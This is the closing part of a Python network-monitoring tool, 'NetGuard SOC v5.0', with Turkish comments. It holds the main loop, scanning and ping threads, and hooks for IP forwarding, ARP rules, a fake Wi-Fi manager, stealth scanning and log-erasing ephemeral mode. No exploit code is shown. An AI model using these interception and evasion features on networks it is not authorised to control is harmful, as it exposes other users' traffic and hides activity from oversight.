    sys.stdout.write("\033[H" + "\n".join(l + "\033[K" for l in L) + "\n\033[J")
    sys.stdout.flush()


# ---------------------------------------------------------------- ana akış
def _init_modular_engines():
    try:
        from netguard_discovery import DiscoveryEngine
        from netguard_inspector import bind_inspector_runtime
        bind_inspector_runtime({
            "CTX": CTX,
            "EVENTS": EVENTS,
            "DNS_LOGS": DNS_LOGS,
            "STEALTH_STATE": STEALTH_STATE,
            "DEV_HIST_LEN": DEV_HIST_LEN,
            "IS_WIN": IS_WIN,
            "HAS_SCAPY": HAS_SCAPY,
            "add_event": add_event,
            "run": run,
            "set_ip_forwarding": set_ip_forwarding,
            "set_fw_block": set_fw_block,
            "read_arp": read_arp,
            "vendor_of": vendor_of,
            "hostname_of": hostname_of,
            "get_http_title": get_http_title,
            "open_ports": open_ports,
            "guess_type": guess_type,
            "parse_clean_site": parse_clean_site,
            "evaluate_automation_rules": evaluate_automation_rules,
            "get_virtual_wlan_nets": get_virtual_wlan_nets,
        })
        CTX["discovery"] = DiscoveryEngine(sys.modules[__name__])
        add_event("bilgi", "Modüler motorlar bağlandı (tek dosya modunda dahili motor aktif)")
    except Exception:
        add_event("bilgi", "Tek dosya modu aktif (dahili keşif ve denetim motorları kullanılıyor)")


def main():
    _init_modular_engines()
    ap = argparse.ArgumentParser(description="NetGuard SOC v5.0 - Sahte Wi-Fi, DPI ve Ağ Kontrol Merkezi")
    ap.add_argument("--iface", help="Arayüz adı (örn. Wi-Fi). Boşsa otomatik")
    ap.add_argument("--gateway", help="Modem IP (boşsa otomatik)")
    ap.add_argument("--subnet", help="Taranacak ağ (örn. 192.168.1.0/24)")
    ap.add_argument("--target", default="8.8.8.8", help="İnternet ping hedefi")
    ap.add_argument("--scan-interval", type=int, default=6, help="Tarama aralığı (sn)")
    ap.add_argument("--json", default=os.path.join(LOG_DIR, "devices.json"))
    ap.add_argument("--host", default="127.0.0.1", help="Web paneli IP (güvenlik nedeniyle yalnızca localhost/loopback)")
    ap.add_argument("--port", type=int, default=8080, help="Web paneli portu")
    ap.add_argument("--no-web", action="store_true", help="Web panelini kapat")
    ap.add_argument("--ephemeral", action="store_true", help="Disk loglarını yazma ve çıkışta geçici log dosyalarını sil")
    ap.add_argument("--low-noise", action="store_true", help="Ağ gürültüsünü azaltmak için tarama aralıklarını ve yoklamaları sınırla")
    args = ap.parse_args()

    global EPHEMERAL_MODE, LOW_NOISE_MODE
    EPHEMERAL_MODE = bool(args.ephemeral)
    LOW_NOISE_MODE = bool(args.low_noise)
    if LOW_NOISE_MODE and args.scan_interval == 6:
        args.scan_interval = 15

    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:
        pass
    if IS_WIN:
        os.system("")

    gateway, gw_iface_ip = find_gateway()
    info = iface_info(name=args.iface) if args.iface else (
        iface_info(ip=gw_iface_ip) if gw_iface_ip else None)
    if not info:
        sys.exit("Ağ arayüzü bulunamadı. --iface \"Wi-Fi\" ile belirt.")
    iface, own_ip, mask, own_mac = info
    gateway = args.gateway or gateway

    if args.subnet:
        net = ipaddress.ip_network(args.subnet, strict=False)
    else:
        net = ipaddress.ip_network(f"{own_ip}/{mask}", strict=False)
        # Gerçek ağ maskesi çok büyükse (örn. taşıyıcı seviyesi /16, /12 gibi
        # devasa ağlar) tüm aralığı taramak pratik değildir; bu durumda IP'nin
        # bulunduğu makul genişlikteki bir /21 dilimine (2046 adres) sınırlanır.
        # Normal ev/ofis ağları (/24, /23, /22, /21) olduğu gibi taranır.
        if net.prefixlen < 21:
            net = ipaddress.ip_network(f"{own_ip}/21", strict=False)

    sc = Scanner(net, gateway, own_ip, own_mac, args.json)
    traffic = Traffic(iface)
    gw_stats = PingStats("Modem")
    net_stats = PingStats("İnternet")
    history = deque(maxlen=HIST_LEN)
    ids_engine = None
    if HAS_SCAPY and HAS_IDS and NetGuardIDS is not None:
        try:
            ids_engine = NetGuardIDS(alert_callback=on_ids_alert)
            ids_engine.start_wifi_monitor(interval_sec=15)
        except Exception as e:
            add_event("uyarı", f"NetGuardIDS başlatılamadı: {e}")
            ids_engine = None

    inspector = DeviceInspector(iface, gateway, own_ip, own_mac, ids_engine=ids_engine)
    fake_wifi = FakeWifiManager()
    fake_wifi.get_status()

    with SESSION_LOCK:
        persisted_sess = load_session_devices()
        for _k, _rec in persisted_sess.items():
            if isinstance(_rec, dict):
                _rec["active"] = False
        SESSION_DEVICES.update(persisted_sess)

    CTX.update({
        "traffic": traffic,
        "scanner": sc,
        "gw": gw_stats,
        "net": net_stats,
        "target": args.target,
        "history": history,
        "inspector": inspector,
        "fake_wifi": fake_wifi,
        "ids_engine": ids_engine,
    })

    web_url = None
    if not args.no_web:
        start_web(args.host, args.port)
        web_url = f"http://{args.host}:{args.port}"
        add_event("bilgi", f"NetGuard SOC v5.0 başlatıldı ({web_url})")

    stop = threading.Event()

    def scan_loop():
        while not stop.is_set():
            if not STEALTH_STATE.get("enabled"):
                try:
                    sc.scan()
                except Exception as e_sl:
                    add_event("uyarı", f"Tarama döngüsü hatası: {e_sl}")
            stop.wait(args.scan_interval)

    threads = [threading.Thread(target=scan_loop, daemon=True),
               threading.Thread(target=ping_loop,
                                args=(net_stats, args.target, stop),
                                daemon=True)]
    if gateway:
        threads.append(threading.Thread(target=ping_loop,
                                        args=(gw_stats, gateway, stop),
                                        daemon=True))
    for t in threads:
        t.start()

    sys.stdout.write("\033[2J")
    try:
        while True:
            t0 = time.monotonic()
            dt = traffic.update()
            inspector.tick_rates(dt)
            history.append({
                "d": round(traffic.cur_d, 3),
                "u": round(traffic.cur_u, 3),
                "gw": gw_stats.h[-1] if gw_stats.h else None,
                "net": net_stats.h[-1] if net_stats.h else None,
            })
            log_traffic_csv(traffic, gw_stats, net_stats)
            render(traffic, gw_stats, net_stats, sc, inspector, args, web_url)
            time.sleep(max(0.05, 1.0 - (time.monotonic() - t0)))
    except KeyboardInterrupt:
        stop.set()
        inspector.stop_event.set()
        if ids_engine:
            ids_engine.stop_wifi_monitor()
        print("\nAktif izleme, DNS engelleri ve ARP kuralları temizleniyor...")
        inspector.release_all()
        if STEALTH_STATE.get("enabled"):
            set_stealth_mode(False)
        cleanup_ephemeral_logs()
        print("Kapatıldı.")


if __name__ == "__main__":
    main()
